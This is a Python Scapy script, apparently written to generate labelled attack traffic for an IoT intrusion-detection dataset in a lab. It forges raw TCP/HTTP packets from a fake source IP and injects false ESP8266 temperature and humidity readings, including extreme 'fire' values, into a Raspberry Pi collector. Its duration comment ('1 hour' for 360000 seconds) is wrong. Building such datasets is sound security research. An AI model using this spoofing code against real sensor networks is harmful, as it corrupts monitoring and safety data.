#!/usr/bin/env python3
"""
mitm_2_scapy_spoof.py — Run on VM2 (192.168.1.156)
ROLE: Sensor Spoofing with fake src_ip

Sends fake ESP8266 binary sensor readings with src_ip=192.168.1.200
(non-existent IP — never conflicts with real sensors)

Pi extractor records as device_200_DDMM.csv → label: Spoofing_Sensor

ESP8266 binary format: struct.pack(">hH", temp*100, hum*100)
  - 2 bytes signed short:   temperature * 100
  - 2 bytes unsigned short: humidity * 100

Usage: sudo python3 mitm_2_scapy_spoof.py
Label: Spoofing_Sensor
"""

from scapy.all import *
import time
import struct
import random

# ── Config ────────────────────────────────────────────────────────────────────
PI_IP      = "192.168.1.215"
FAKE_IP    = "192.168.1.200"   # non-existent IP → clean labeling
IFACE      = "eth0"
INTERVAL   = 10                # seconds between readings (same as real ESP8266)
DURATION   = 360000              # 1 hour

# Spoof profiles — mix of extreme and plausible-but-wrong values
SPOOF_PROFILES = [
    {"temp": 99.9,  "hum": 0.0},    # extreme heat
    {"temp": -40.0, "hum": 100.0},  # extreme cold
    {"temp": 35.0,  "hum": 75.0},   # plausible-but-wrong
    {"temp": 85.0,  "hum": 5.0},    # fire simulation
    {"temp": -10.0, "hum": 98.0},   # frost simulation
]


def build_esp8266_packet(temp, hum, sport):
    """
    Build raw TCP packet matching ESP8266 binary POST exactly.

    ESP8266 Arduino code:
        int16_t  tempInt = (int16_t)(temperature * 100);
        uint16_t humInt  = (uint16_t)(humidity * 100);
        payload[0] = (tempInt >> 8) & 0xFF;
        payload[1] = tempInt & 0xFF;
        payload[2] = (humInt >> 8) & 0xFF;
        payload[3] = humInt & 0xFF;
    """
    temp_int = int(temp * 100)
    hum_int  = max(0, min(65535, int(hum * 100)))
    binary_payload = struct.pack('>hH', temp_int, hum_int)

    # Match ESP8266 HTTP headers exactly (no Connection: close)
    http_request = (
        f"POST /sensor HTTP/1.1\r\n"
        f"Host: {PI_IP}:5000\r\n"
        f"Content-Type: application/octet-stream\r\n"
        f"Content-Length: 4\r\n"
        f"\r\n"
    ).encode() + binary_payload

    pkt = IP(src=FAKE_IP,      # fake non-existent IP
             dst=PI_IP) / \
          TCP(sport=sport,
              dport=5000,
              flags="PA",      # PSH+ACK — data packet
              seq=random.randint(1000, 9999999)) / \
          Raw(load=http_request)

    return pkt


def main():
    print("=" * 60)
    print("ESP8266 Sensor Spoofing — VM2 (192.168.1.156)")
    print("=" * 60)
    print(f"Fake src IP:  {FAKE_IP} (non-existent)")
    print(f"Target Pi:    {PI_IP}:5000")
    print(f"Format:       ESP8266 binary (struct pack >hH)")
    print(f"Interval:     {INTERVAL}s")
    print(f"Duration:     {DURATION}s")
    print(f"Label:        Spoofing_Sensor")
    print(f"Output file:  device_200_DDMM.csv (on Pi)")
    print()

    end_time = time.time() + DURATION
    cycle    = 0

    try:
        while time.time() < end_time:
            profile = SPOOF_PROFILES[cycle % len(SPOOF_PROFILES)]
            temp    = profile["temp"] + random.uniform(-0.5, 0.5)
            hum     = profile["hum"]  + random.uniform(-0.5, 0.5)
            sport   = random.randint(49152, 65535)

            pkt = build_esp8266_packet(temp, hum, sport)
            send(pkt, iface=IFACE, verbose=False)
            cycle += 1

            print(f"[SPOOF] src={FAKE_IP} temp={temp:.1f}°C "
                  f"hum={hum:.1f}% (packet {cycle})")

            time.sleep(INTERVAL + random.uniform(-0.5, 0.5))

    except KeyboardInterrupt:
        print(f"\n[*] Stopped after {cycle} packets")

    print(f"[+] Done — sent {cycle} spoofed ESP8266 packets")


if __name__ == "__main__":
    main()
